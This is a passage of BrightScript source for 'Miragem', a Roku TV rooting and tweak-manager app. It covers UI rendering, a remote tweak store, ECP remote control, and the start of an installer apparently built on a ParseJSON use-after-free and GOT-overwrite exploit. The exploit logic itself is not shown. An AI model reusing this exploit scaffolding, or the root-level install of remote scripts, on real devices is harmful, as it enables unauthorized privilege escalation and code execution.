    s = Str(n).Trim()
    if Len(s) < 2 then s = "0" + s
    return s
end function

sub updateNavVisual()
    idx = m.navIndex
    if idx < 0 then idx = 0
    if idx > m.nav.Count() - 1 then idx = m.nav.Count() - 1
    for i = 0 to m.nav.Count() - 1
        lb = m.top.findNode("nav" + Str(i).Trim())
        if lb <> invalid then
            key = m.nav[i]
            lb.text = T("nav_" + key)
            if i = idx then
                lb.color = "0x372A40FF"
            else
                lb.color = "0x6F5F78FF"
            end if
        end if
    end for
    m.top.findNode("navActive").translation = [0, idx * 86]
    m.top.findNode("navHalo").translation = [-6, idx * 86 - 5]
    m.top.findNode("navHalo").visible = (m.zone = "nav")
end sub

sub updateHeader()
    updateNavVisual()
    lb = m.top.findNode("langBadge")
    lb.text = UCase(m.lang)
    mgrUp = m.statusOnline
    storeUp = m.storeOnline
    p = "manager: "
    if mgrUp then
        p = p + "online"
    else
        p = p + "offline"
    end if
    p = p + " · loja: "
    if storeUp then
        p = p + "online"
    else
        p = p + "offline"
    end if
    p = p + " · " + hostOf(m.manager)
    pill = m.top.findNode("pill")
    pill.text = p
    if mgrUp then
        pill.color = "0x2F7D5BFF"
    else
        pill.color = "0xA3505FFF"
    end if

    dt = CreateObject("roDateTime")
    dt.ToLocalTime()
    clk = pad2(dt.GetDayOfMonth()) + "/" + pad2(dt.GetMonth()) + "/" + Str(dt.GetYear()).Trim() + "  " + pad2(dt.GetHours()) + ":" + pad2(dt.GetMinutes())
    m.top.findNode("clock").text = clk

    nf = T("nav_foot") + hostOf(m.manager) + Chr(10) + "loja:" + Chr(10) + hostOf(m.storeUrl) + Chr(10) + Chr(10) + "TV IP: " + m.tvIp
    m.top.findNode("navFoot").text = nf
    updateHints()
end sub

sub updateHints()
    h = m.top.findNode("hints")
    if m.view = "installer" then
        if m.installer.stage = "running" then
            h.text = "Instalando... nao saia do app · aguarde o manager abrir"
        else
            h.text = "↑↓ escolher · OK acionar · Back voltar/sair"
        end if
        return
    end if
    if m.zone = "nav" then
        h.text = T("hint_nav")
    else
        h.text = T("hint_content")
    end if
    if m.modalOpen then h.text = T("hint_modal")
end sub

sub refreshView()
    updateHeader()
    renderCurrentView()
end sub

sub showView(view as String)
    m.view = view
    if view = "home" then
        loadHome(false)
    else if view = "tweaks" then
        loadTweaks(false)
    else if view = "system" then
        loadSystem(false)
    else if view = "logs" then
        loadLogs(false)
    else if view = "store" then
        loadStore(false)
    end if
    refreshView()
end sub

function navIndexForView(view as String) as Integer
    if view = "logs" then return 2
    for i = 0 to m.nav.Count() - 1
        if m.nav[i] = view then return i
    end for
    return 0
end function

sub setViewFromNav()
    v = m.nav[m.navIndex]
    m.sel = 0
    m.scroll = 0
    m.zone = "nav"
    showView(v)
    updateFocusVisual()
end sub

sub gotoView(view as String)
    m.navIndex = navIndexForView(view)
    m.sel = 0
    m.scroll = 0
    m.zone = "nav"
    showView(view)
    if m.rows.Count() > 0 then
        m.zone = "content"
    end if
    updateFocusVisual()
end sub

function currentMaxRows() as Integer
    if m.view = "installer" then return 3
    if m.view = "home" then return m.maxRowsHome
    return m.maxRows
end function

sub updateFocusVisual()
    updateNavVisual()
    updateHints()
    for i = 0 to m.visibleRows.Count() - 1
        idx = m.scroll + i
        m.visibleRows[i].focused = (m.zone = "content" and idx = m.sel)
    end for
end sub

sub clearChildren(g as Object)
    if g = invalid then return
    while g.getChildCount() > 0
        g.removeChild(g.getChild(0))
    end while
end sub

function mkRow(title as String, subtitle as String, action as String, tag as String, data, accent as String) as Object
    return { title: title, subtitle: subtitle, action: action, tag: tag, data: data, accent: accent }
end function

sub renderRows(maxRows as Integer)
    rg = m.top.findNode("rows")
    clearChildren(rg)
    m.visibleRows = []
    n = m.rows.Count()
    pe = m.top.findNode("panelEmpty")
    if n = 0 then
        pe.visible = true
        if m.emptyText = invalid then m.emptyText = ""
        pe.text = m.emptyText
        return
    end if
    pe.visible = false
    if m.sel < 0 then m.sel = 0
    if m.sel > n - 1 then m.sel = n - 1
    if m.scroll > m.sel then m.scroll = m.sel
    if m.sel > m.scroll + maxRows - 1 then m.scroll = m.sel - maxRows + 1
    if m.scroll < 0 then m.scroll = 0
    if m.scroll > n - maxRows then m.scroll = n - maxRows
    if m.scroll < 0 then m.scroll = 0
    for local = 0 to maxRows - 1
        idx = m.scroll + local
        if idx >= n then exit for
        r = m.rows[idx]
        node = CreateObject("roSGNode", "MiragemRow")
        node.translation = [0, local * 86]
        node.title = r.title
        node.subtitle = r.subtitle
        node.action = r.action
        node.accent = r.accent
        node.focused = (m.zone = "content" and idx = m.sel)
        rg.appendChild(node)
        m.visibleRows.Push(node)
    end for
end sub

' ---------------------------------------------------------------- tiles

sub renderHomeTiles()
    tg = m.top.findNode("tiles")
    clearChildren(tg)
    sOn = m.statusOnline and m.statusData <> invalid
    if sOn then
        rootFlag = jsonFlag(m.statusData, "root")
        ver = getStr(m.statusData, "version")
        model = getStr(m.statusData, "model")
        if ver = "" then ver = T("online")
        addTile(tg, 0, T("tile_root"), T("on"), clip(ver + " · " + model, 32), "0x2F7D5BFF")
        if not rootFlag then
            tg.getChild(0).value = T("off")
            tg.getChild(0).dotColor = "0xA3505FFF"
        end if
        tvsh = jsonFlag(m.statusData, "tvsh")
        dev = jsonFlag(m.statusData, "devmode")
        sv = T("on")
        dcol = "0x2F7D5BFF"
        if not tvsh then
            sv = T("off")
            dcol = "0xA3505FFF"
        end if
        dsub = "tvsh 2222 · devmode "
        if dev then
            dsub = dsub + T("on")
        else
            dsub = dsub + T("off")
        end if
        addTile(tg, 2, T("tile_shell"), sv, dsub, dcol)
    else
        addTile(tg, 0, T("tile_root"), T("offline"), hostOf(m.manager), "0xA3505FFF")
        addTile(tg, 2, T("tile_shell"), "—", hostOf(m.manager), "0x9A8FA3FF")
    end if

    if m.sysinfo <> invalid then
        sr = jsonFlag(m.sysinfo, "superroot")
        sv2 = T("off")
        col2 = "0xA3505FFF"
        if sr then
            sv2 = T("on")
            col2 = "0x2F7D5BFF"
        end if
        addTile(tg, 1, T("tile_superroot"), sv2, "findtask=" + Str(getInt(m.sysinfo, "findtask")).Trim() + " · lock=" + Str(getInt(m.sysinfo, "lock")).Trim(), col2)
    else
        addTile(tg, 1, T("tile_superroot"), "—", hostOf(m.manager), "0x9A8FA3FF")
    end if

    if m.storeOnline and m.storeData <> invalid then
        cnt = 0
        if m.storeData.tweaks <> invalid then cnt = m.storeData.tweaks.Count()
        addTile(tg, 3, T("tile_store"), T("online"), Str(cnt).Trim() + " tweaks · " + hostOf(m.storeUrl), "0x2F7D5BFF")
    else
        addTile(tg, 3, T("tile_store"), T("offline"), hostOf(m.storeUrl), "0xA3505FFF")
    end if
end sub

sub addTile(tg as Object, idx as Integer, label as String, value as String, subText as String, dotColor as String)
    t = CreateObject("roSGNode", "MiragemTile")
    t.translation = [idx * 354, 0]
    t.label = label
    t.value = value
    t.sub = subText
    t.dotColor = dotColor
    tg.appendChild(t)
end sub

' ---------------------------------------------------------------- views

sub renderCurrentView()
    m.emptyText = ""
    if m.view = "installer" then
        renderInstallerView()
        return
    end if
    m.top.findNode("instLog").visible = false
    m.top.findNode("instLogBg").visible = false
    if m.view = "home" then
        renderHome()
    else if m.view = "tweaks" then
        renderTweaks()
    else if m.view = "system" then
        renderSystem()
    else if m.view = "logs" then
        renderLogs()
    else if m.view = "control" then
        renderControl()
    else if m.view = "store" then
        renderStore()
    else if m.view = "settings" then
        renderSettings()
    end if
end sub

sub setViewHeader(eyebrow as String, title as String, subText as String)
    m.top.findNode("eyebrow").text = eyebrow
    m.top.findNode("viewTitle").text = title
    m.top.findNode("viewSub").text = subText
end sub

function storeTweakCount() as Integer
    if m.storeData <> invalid and m.storeData.tweaks <> invalid then return m.storeData.tweaks.Count()
    return 0
end function

function installedCount() as Integer
    n = 0
    for each k in m.installed
        n = n + 1
    end for
    return n
end function

sub renderHome()
    setViewHeader(T("eyebrow"), T("home_title"), T("home_sub"))
    m.top.findNode("tiles").visible = true
    m.top.findNode("rows").translation = [416, 478]
    m.rows = []

    if m.statusOnline then
        m.rows.Push(mkRow(T("home_refresh"), hostOf(m.manager) + " · " + T("online"), T("refresh"), "home_refresh", invalid, "0x4B3A55FF"))
        m.rows.Push(mkRow(T("manager_online"), m.manager + " · root uid 0", "", "", invalid, "0x2F7D5BFF"))
    else
        m.rows.Push(mkRow(T("home_refresh"), hostOf(m.manager) + " · " + T("offline"), T("refresh"), "home_refresh", invalid, "0xA3505FFF"))
        m.rows.Push(mkRow(T("manager_offline"), T("manager_offline_sub"), "", "", invalid, "0xA3505FFF"))
    end if
    m.rows.Push(mkRow(T("home_tweaks"), Str(storeTweakCount()).Trim() + " tweaks na loja · " + Str(installedCount()).Trim() + " instalados", T("open"), "goto_tweaks", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("home_system"), hostOf(m.manager) + " · /api/sysinfo · /api/diag · /api/logs", T("open"), "goto_system", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("home_control"), "ECP via /api/remote · active-app · launch", T("open"), "goto_control", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("home_store"), hostOf(m.storeUrl) + " · index.json", T("open"), "goto_store", invalid, "0x4B3A55FF"))

    renderHomeTiles()
    renderRows(m.maxRowsHome)
    m.top.findNode("footer").text = "Miragem " + m.appVersion + " · manager " + hostOf(m.manager) + " · loja " + hostOf(m.storeUrl) + " · TV IP " + m.tvIp
end sub

sub renderTweaks()
    setViewHeader(T("eyebrow"), T("tweaks_title"), T("tweaks_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []

    mgrTxt = "manager " + T("online")
    if not m.statusOnline then mgrTxt = "manager " + T("offline")
    m.rows.Push(mkRow(T("tw_refresh"), hostOf(m.storeUrl) + " · " + mgrTxt, T("refresh"), "tw_refresh", invalid, "0x4B3A55FF"))
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("tw_offline"), "", "", invalid, "0xA3505FFF"))
    end if

    idx = invalid
    base = ""
    if m.storeData <> invalid then
        idx = m.storeData
        base = m.storeBase
    else if m.twRepoIndex <> invalid then
        idx = m.twRepoIndex
        base = m.repoBase
    end if

    if idx = invalid then
        if m.storeLoaded then
            m.rows.Push(mkRow(T("tw_store_fail"), hostOf(m.storeUrl) + " · " + m.storeError, T("retry"), "tw_refresh", invalid, "0xA3505FFF"))
        else
            m.rows.Push(mkRow(T("loading"), hostOf(m.storeUrl), "", "", invalid, "0x4B3A55FF"))
        end if
    else
        addCatalogRows(idx, base)
    end if

    renderRows(m.maxRows)
    st = "tweaks: " + Str(storeTweakCount()).Trim() + " · instalados: " + Str(installedCount()).Trim()
    st = st + " · engine: "
    if m.twEngine then
        st = st + "sim"
    else
        st = st + "nao"
    end if
    st = st + " · youtube: " + Str(m.twYoutube).Trim()
    m.top.findNode("footer").text = st
end sub

sub renderStore()
    setViewHeader(T("eyebrow"), T("store_title"), T("store_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    m.rows.Push(mkRow(T("store_refresh"), hostOf(m.storeUrl), T("refresh"), "store_refresh", invalid, "0x4B3A55FF"))
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("tw_offline"), "", "", invalid, "0xA3505FFF"))
    end if
    if m.storeData = invalid then
        if m.storeLoaded then
            m.rows.Push(mkRow(T("tw_store_fail"), hostOf(m.storeUrl) + " · " + m.storeError, T("retry"), "store_refresh", invalid, "0xA3505FFF"))
        else
            m.emptyText = T("loading")
        end if
    else
        nm = getStr(m.storeData, "name")
        desc = getStr(m.storeData, "description")
        upd = getStr(m.storeData, "updated")
        cnt = storeTweakCount()
        m.rows.Push(mkRow(nm, hostOf(m.storeUrl) + " · " + clip(desc, 90) + " · " + Str(cnt).Trim() + " tweaks · " + upd, "", "", invalid, "0x2F7D5BFF"))
        addCatalogRows(m.storeData, m.storeBase)
    end if
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Loja: " + m.storeUrl + " · " + Str(storeTweakCount()).Trim() + " tweaks"
end sub

sub addCatalogRows(idx as Object, base as String)
    if idx = invalid then return
    twks = idx.tweaks
    if twks = invalid then return
    cats = idx.categories
    catNames = {}
    if cats <> invalid then
        for each c in cats
            cid = getStr(c, "id")
            cname = getStr(c, "name")
            if cname = "" then cname = cid
            if cid <> "" then catNames[cid] = cname
        end for
    end if
    used = {}
    if cats <> invalid then
        for each c in cats
            cid = getStr(c, "id")
            cname = getStr(c, "name")
            if cname = "" then cname = cid
            for each tw in twks
                tid = getStr(tw, "id")
                if tid <> "" and not used.DoesExist(tid) and getStr(tw, "category") = cid then
                    addCatalogRow(tw, cname, base)
                    used[tid] = true
                end if
            end for
        end for
    end if
    for each tw in twks
        tid = getStr(tw, "id")
        if tid <> "" and not used.DoesExist(tid) then
            cid = getStr(tw, "category")
            cname = cid
            if catNames.DoesExist(cid) then cname = catNames[cid]
            addCatalogRow(tw, cname, base)
            used[tid] = true
        end if
    end for
end sub

sub addCatalogRow(tw as Object, catName as String, base as String)
    tid = getStr(tw, "id")
    name = getStr(tw, "name")
    if name = "" then name = tid
    ver = getStr(tw, "version")
    desc = getStr(tw, "description")
    typ = getStr(tw, "type")
    if typ = "" then typ = "script"
    exp = jsonFlag(tw, "experimental")
    isInst = false
    if m.installed.DoesExist(tid) then isInst = true
    kind = "install"
    act = T("install")
    col = "0x4B3A55FF"
    if isInst then
        kind = "restore"
        act = T("restore")
        col = "0x2F7D5BFF"
    else if exp then
        col = "0xA3505FFF"
    end if
    title = name
    if ver <> "" then title = title + "  v" + ver
    if exp then title = title + "  [" + T("experimental") + "]"
    subText = clip(catName + " · " + typ + " · " + desc, 150)
    data = { tw: tw, kind: kind, base: base, id: tid, name: name }
    m.rows.Push(mkRow(title, subText, act, "tw_run", data, col))
end sub

sub renderSystem()
    setViewHeader(T("eyebrow"), T("system_title"), T("system_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    m.rows.Push(mkRow(T("sys_refresh"), hostOf(m.manager), T("refresh"), "sys_refresh", invalid, "0x4B3A55FF"))
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("manager_offline_sub"), "", "", invalid, "0xA3505FFF"))
    end if

    if m.sysinfo <> invalid then
        si = m.sysinfo
        fw = getStr(si, "firmware")
        model = getStr(si, "model")
        up = getInt(si, "uptime")
        m.rows.Push(mkRow(T("sys_info_sys"), "firmware " + fw + " · modelo " + model + " · uptime " + fmtUptime(up) + " · IP " + m.tvIp, "", "", invalid, "0x2F7D5BFF"))
        mt = getInt(si, "mem_total_kb")
        mf = getInt(si, "mem_free_kb")
        tt = getInt(si, "tmp_total_kb")
        tf = getInt(si, "tmp_free_kb")
        nt = getInt(si, "nvram_total_kb")
        nf = getInt(si, "nvram_free_kb")
        m.rows.Push(mkRow(T("sys_info_mem"), "RAM " + fmtMB(mf) + " livres de " + fmtMB(mt) + " · /tmp " + fmtMB(tf) + " de " + fmtMB(tt) + " · NVRAM " + fmtMB(nf) + " de " + fmtMB(nt), "", "", invalid, "0x4B3A55FF"))
        rtxt = "root sim"
        if not jsonFlag(si, "root") then rtxt = "root nao"
        stxt = "superroot nao"
        if jsonFlag(si, "superroot") then stxt = "superroot sim"
        m.rows.Push(mkRow(T("sys_info_root"), rtxt + " · " + stxt + " · findtask=" + Str(getInt(si, "findtask")).Trim() + " · lock=" + Str(getInt(si, "lock")).Trim(), "", "", invalid, "0x2F7D5BFF"))
        dnsTxt = ""
        if si.dns <> invalid then
            for each d in si.dns
                if dnsTxt <> "" then dnsTxt = dnsTxt + ", "
                dnsTxt = dnsTxt + d
            end for
        end if
        ub = "nao"
        if jsonFlag(si, "update_blocked") then ub = "sim"
        m.rows.Push(mkRow(T("sys_info_net"), "DNS " + dnsTxt + " · update bloqueado: " + ub + " · tweaks instalados: " + Str(getInt(si, "tweaks_installed")).Trim(), "", "", invalid, "0x4B3A55FF"))
    end if

    m.rows.Push(mkRow(T("sys_logs"), "/api/logs · miragemd · home-lite · dmesg", T("open"), "goto_logs", invalid, "0x4B3A55FF"))

    if m.diag = invalid then
        if m.diagError <> "" then
            m.rows.Push(mkRow("Diagnóstico indisponível", m.diagError, T("retry"), "sys_refresh", invalid, "0xA3505FFF"))
        end if
    else
        sm = m.diag.summary
        if sm <> invalid then
            st = T("sys_summary") + ": " + Str(getInt(sm, "ok")).Trim() + " ok · " + Str(getInt(sm, "warn")).Trim() + " avisos · " + Str(getInt(sm, "fail")).Trim() + " falhas"
            m.rows.Push(mkRow(st, "GET /api/diag", "", "", invalid, "0x4B3A55FF"))
        end if
        checks = m.diag.checks
        if checks <> invalid then
            for each c in checks
                lev = LCase(getStr(c, "level"))
                col = "0x4B3A55FF"
                if lev = "ok" then col = "0x2F7D5BFF"
                if lev = "warn" then col = "0xB8860BFF"
                if lev = "fail" then col = "0xA3505FFF"
                m.rows.Push(mkRow(getStr(c, "name"), getStr(c, "detail"), UCase(lev), "", invalid, col))
            end for
        end if
    end if
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Sistema · /api/sysinfo · /api/diag · manager " + hostOf(m.manager)
end sub

sub renderLogs()
    setViewHeader(T("eyebrow"), T("logs_title"), T("logs_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    m.rows.Push(mkRow(T("logs_refresh"), hostOf(m.manager), T("refresh"), "logs_refresh", invalid, "0x4B3A55FF"))
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("manager_offline_sub"), "", "", invalid, "0xA3505FFF"))
    end if
    if m.logs = invalid then
        if m.logsError <> "" then
            m.rows.Push(mkRow("Logs indisponíveis", m.logsError, T("retry"), "logs_refresh", invalid, "0xA3505FFF"))
        end if
    else
        lgs = m.logs.logs
        if lgs <> invalid then
            for each lg in lgs
                txt = getStr(lg, "text")
                m.rows.Push(mkRow(getStr(lg, "name"), getStr(lg, "id") + " · " + Str(Len(txt)).Trim() + " chars", T("log_view"), "log_view", lg, "0x4B3A55FF"))
            end for
        end if
    end if
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Logs · GET /api/logs"
end sub

sub renderControl()
    setViewHeader(T("eyebrow"), T("control_title"), T("control_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("manager_offline_sub"), "", "", invalid, "0xA3505FFF"))
    end if
    keys = [
        { k: "Home", l: "ctrl_home" }, { k: "Back", l: "ctrl_back" },
        { k: "Up", l: "ctrl_up" }, { k: "Down", l: "ctrl_down" },
        { k: "Left", l: "ctrl_left" }, { k: "Right", l: "ctrl_right" },
        { k: "Select", l: "ctrl_ok" }, { k: "Play", l: "ctrl_play" },
        { k: "VolumeUp", l: "ctrl_volup" }, { k: "VolumeDown", l: "ctrl_voldown" },
        { k: "Mute", l: "ctrl_mute" }, { k: "Power", l: "ctrl_power" },
        { k: "Info", l: "ctrl_info" }, { k: "Replay", l: "ctrl_replay" },
        { k: "Fwd", l: "ctrl_fwd" }, { k: "Rev", l: "ctrl_rev" }
    ]
    for each kk in keys
        m.rows.Push(mkRow(T(kk.l), "ECP key · " + kk.k, T("send"), "remote_key", kk.k, "0x4B3A55FF"))
    end for
    m.rows.Push(mkRow(T("ctrl_reload"), "POST /api/remote · action=reload", T("send"), "remote_reload", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("ctrl_query"), "action=query · path=active-app", T("send"), "remote_query", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("ctrl_launch") + ": " + m.launchId, "action=launch · id=" + m.launchId, T("send"), "remote_launch", invalid, "0x2F7D5BFF"))
    m.rows.Push(mkRow(T("ctrl_setid"), "abre o teclado para digitar o ID", T("edit"), "remote_setid", invalid, "0x4B3A55FF"))
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Controle ECP via manager " + hostOf(m.manager) + " · app padrão: " + m.launchId
end sub

sub renderSettings()
    setViewHeader(T("eyebrow"), T("settings_title"), T("settings_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    m.rows.Push(mkRow(T("set_manager"), m.manager, T("edit"), "settings_edit_manager", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_store"), m.storeUrl, T("edit"), "settings_edit_store", invalid, "0x4B3A55FF"))
    langAct = "PT → EN"
    if m.lang = "en" then langAct = "EN → PT"
    m.rows.Push(mkRow(T("set_lang"), "Português (PT) · English (EN)", langAct, "settings_lang", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_launchid"), m.launchId, T("edit"), "remote_setid", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_test"), "GET /api/status · /api/sysinfo · /index.json", T("test"), "settings_test", invalid, "0x2F7D5BFF"))
    m.rows.Push(mkRow(T("set_reset"), m.defaultManager + " · " + m.defaultStore, T("reset"), "settings_reset", invalid, "0xA3505FFF"))
    m.rows.Push(mkRow(T("set_info"), "Miragem " + m.appVersion + " · SceneGraph · roRegistrySection(Miragem) + pkg:/config.json · store " + hostOf(m.storeUrl), "", "", invalid, "0x4B3A55FF"))
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Ajustes salvos em roRegistrySection(Miragem) · manager " + m.manager + " · loja " + m.storeUrl
end sub

' ---------------------------------------------------------------- actions

sub resetDefaults()
    m.manager = m.defaultManager
    m.storeUrl = m.defaultStore
    m.launchId = m.defaultLaunchId
    m.storeBase = m.storeUrl
    m.storeData = invalid
    m.storeOnline = false
    m.storeError = ""
    m.twRepoIndex = invalid
    m.twFallbackTried = false
    m.statusData = invalid
    m.statusOnline = false
    m.sysinfo = invalid
    m.diag = invalid
    m.logs = invalid
    m.installed = {}
    m.statusLoaded = false
    m.sysLoaded = false
    m.diagLoaded = false
    m.logsLoaded = false
    m.twStatusLoaded = false
    m.twReposLoaded = false
    m.storeLoaded = false
    saveConfig()
    showToast(T("toast_reset"))
    showView(m.view)
end sub

sub refreshCurrent()
    if m.view = "home" then
        loadHome(true)
    else if m.view = "tweaks" then
        loadTweaks(true)
    else if m.view = "system" then
        loadSystem(true)
    else if m.view = "logs" then
        loadLogs(true)
    else if m.view = "store" then
        loadStore(true)
    else
        showToast(T("toast_refresh"))
    end if
    refreshView()
end sub

sub activateRow(index as Integer)
    if index < 0 or index >= m.rows.Count() then return
    r = m.rows[index]
    tag = r.tag
    if tag = "" then return
    d = r.data
    if tag = "inst_start_pj" then
        startParseJsonInstall()
        return
    else if tag = "inst_show_ginga" then
        m.installer.stage = "ginga"
        m.sel = 0
        renderInstallerView()
        updateFocusVisual()
        return
    else if tag = "inst_check_root" then
        installCheckRootAction()
        return
    else if tag = "inst_menu" then
        m.installer.stage = "menu"
        m.sel = 0
        renderInstallerView()
        updateFocusVisual()
        return
    end if
    if tag = "home_refresh" then
        loadHome(true)
    else if tag = "goto_tweaks" then
        gotoView("tweaks")
    else if tag = "goto_system" then
        gotoView("system")
    else if tag = "goto_control" then
        gotoView("control")
    else if tag = "goto_store" then
        gotoView("store")
    else if tag = "goto_logs" then
        gotoView("logs")
    else if tag = "sys_refresh" then
        loadSystem(true)
    else if tag = "logs_refresh" then
        loadLogs(true)
    else if tag = "tw_refresh" then
        loadTweaks(true)
    else if tag = "store_refresh" then
        loadStore(true)
    else if tag = "tw_run" then
        if d <> invalid then
            runTweak(d.tw, d.kind, d.base)
        end if
    else if tag = "log_view" then
        if d <> invalid then
            txt = getStr(d, "text")
            if txt = "" then txt = "(vazio)"
            showModal(getStr(d, "name"), tailText(txt, 3600), T("modal_hint"))
        end if
    else if tag = "remote_key" then
        sendRemote("key", d, "", "")
    else if tag = "remote_reload" then
        sendRemote("reload", "", "", "")
    else if tag = "remote_query" then
        sendRemote("query", "", "", "active-app")
    else if tag = "remote_launch" then
        sendRemote("launch", "", m.launchId, "")
    else if tag = "remote_setid" then
        openKeyboard(T("ctrl_setid"), m.launchId, "launchId")
    else if tag = "settings_edit_manager" then
        openKeyboard(T("set_manager"), m.manager, "manager")
    else if tag = "settings_edit_store" then
        openKeyboard(T("set_store"), m.storeUrl, "store")
    else if tag = "settings_lang" then
        toggleLang()
        refreshView()
    else if tag = "settings_test" then
        loadHome(true)
    else if tag = "settings_reset" then
        resetDefaults()
    end if
end sub

' ---------------------------------------------------------------- modal / keyboard

sub showModal(title as String, body as String, hint as String)
    m.top.findNode("modalTitle").text = title
    m.top.findNode("modalBody").text = body
    if hint = "" then hint = T("modal_hint")
    m.top.findNode("modalHint").text = hint
    m.top.findNode("modal").visible = true
    m.modalOpen = true
    updateHints()
end sub

sub closeModal()
    m.top.findNode("modal").visible = false
    m.modalOpen = false
    updateHints()
    updateFocusVisual()
end sub

sub showToast(t as String)
    m.top.findNode("toast").text = t
    m.top.findNode("toast").visible = true
    m.top.findNode("toastBg").visible = true
    m.toastTicks = 8
end sub

sub hideToast()
    m.top.findNode("toast").visible = false
    m.top.findNode("toastBg").visible = false
end sub

sub openKeyboard(title as String, current as String, target as String)
    if m.kbDialog <> invalid then return
    dlg = CreateObject("roSGNode", "KeyboardDialog")
    if dlg = invalid then
        showToast("Teclado indisponível")
        return
    end if
    dlg.title = title
    dlg.message = T("kb_hint")
    dlg.buttons = [T("kb_ok"), T("kb_cancel")]
    dlg.text = current
    dlg.observeField("buttonSelected", "onKeyboardButton")
    m.kbDialog = dlg
    m.kbTarget = target
    m.top.appendChild(dlg)
    dlg.setFocus(true)
end sub

sub closeKeyboardCancel()
    if m.kbDialog <> invalid then
        m.top.removeChild(m.kbDialog)
        m.kbDialog = invalid
        m.kbTarget = ""
        m.top.setFocus(true)
        refreshView()
    end if
end sub

sub onKeyboardButton(ev as Object)
    if m.kbDialog = invalid then return
    idx = ev.GetData()
    txt = m.kbDialog.text
    target = m.kbTarget
    m.top.removeChild(m.kbDialog)
    m.kbDialog = invalid
    m.kbTarget = ""
    m.top.setFocus(true)

    if idx = 0 then
        txt = TrimStr(txt)
        if txt <> "" then
            if target = "manager" then
                m.manager = trimSlash(txt)
                saveConfig()
                clearDataFlags()
                showToast(T("toast_saved"))
                showView(m.view)
            else if target = "store" then
                m.storeUrl = trimSlash(txt)
                m.storeBase = m.storeUrl
                saveConfig()
                clearDataFlags()
                showToast(T("toast_saved"))
                showView(m.view)
            else if target = "launchId" then
                m.launchId = txt
                saveConfig()
                showToast(T("toast_saved"))
                refreshView()
            end if
        end if
    end if
    refreshView()
end sub

sub clearDataFlags()
    m.statusData = invalid
    m.statusOnline = false
    m.statusLoaded = false
    m.sysinfo = invalid
    m.sysLoaded = false
    m.diag = invalid
    m.diagLoaded = false
    m.diagError = ""
    m.logs = invalid
    m.logsLoaded = false
    m.logsError = ""
    m.storeData = invalid
    m.storeOnline = false
    m.storeLoaded = false
    m.storeError = ""
    m.twRepoIndex = invalid
    m.twRepos = []
    m.twReposLoaded = false
    m.twStatusLoaded = false
    m.installed = {}
    m.twFallbackTried = false
end sub

' ---------------------------------------------------------------- instalador (ParseJSON UAF + Ginga)

function newInstallerState() as Object
    return {
        stage: "menu",
        phase: "",
        logText: "",
        fakeJ: invalid,
        fakeV: invalid,
        origStrtod: 0,
        sysAddr: 0,
        idxByte: 0,
        gotOverwritten: false,
        cmds: invalid,
        target: invalid,
        kernelTarget: invalid,
        waitTicks: 0,
        timeoutTicks: 0,
        fallbackMsg: "",
        kernelText: "",
        deviceInfo: "",
        ecpInfo: invalid,
        hold: invalid,
        discoveryDone: false,
        discoveryNote: "",
        classCandidates: [],
        domainCandidates: [],
        discoveryJ: invalid,
        discoveryHold: invalid,
        discoveryArr: invalid,
        discoveryDrain: invalid,
        discoveryJ2: invalid,
        discoveryHold2: invalid,
        discoveryArr2: invalid,
        discoveryDrain2: invalid,
        disc: invalid,
        discOk: false,
        discSummary: ""
    }
end function

function loadTargetsFile(path as String) as Object
    raw = ReadAsciiFile(path)
    if raw = invalid or raw = "" then return []
    j = parseJson(raw)
    if j <> invalid and j.targets <> invalid then return j.targets
    return []
end function

function targetCount(a as Object) as Integer
    if a = invalid then return 0
    return a.Count()
end function

function targetIds(a as Object) as String
    if a = invalid or a.Count() = 0 then return "(vazio)"
    s = ""
    for each t in a
        id = getStr(t, "id")
        if id = "" then id = "?"
        if s <> "" then s = s + ","
        s = s + id
    end for
    return s
end function

function xmlValue(xml as String, tag as String) as String
    if xml = invalid or xml = "" then return ""
    a = "<" + tag + ">"
    b = "</" + tag + ">"
    p = Instr(1, xml, a)
    if p = 0 then return ""
    st = p + Len(a)
    e = Instr(st, xml, b)
    if e = 0 then return ""
    return TrimStr(Mid(xml, st, e - st))
end function

function kvLine(text as String, key as String) as String
    if text = invalid or text = "" then return ""
    pre = key + "="
    start = 1
    while start <= Len(text)
        nl = Instr(start, text, Chr(10))
        if nl = 0 then nl = Len(text) + 1
        line = TrimStr(Mid(text, start, nl - start))
        if Left(line, Len(pre)) = pre then return TrimStr(Mid(line, Len(pre) + 1))
        start = nl + 1
    end while
    return ""
end function

function osCompatible(targetOs as String, info as Object) as Boolean
    tos = TrimStr(targetOs)
    if tos = "" then return false
    dos = TrimStr("" + info.os)
    db = TrimStr("" + info.build)
    if dos = "" then return false
    if tos = dos then return true
    if db <> "" and (tos = dos + "." + db or Instr(1, tos, db) > 0) and Left(tos, Len(dos)) = dos then return true
    if Left(tos, Len(dos) + 1) = dos + "." then
        if db = "" or Instr(1, tos, db) > 0 then return true
    end if
    return false
end function

function hexToInt(s as String) as Integer
    t = LCase(TrimStr(s))
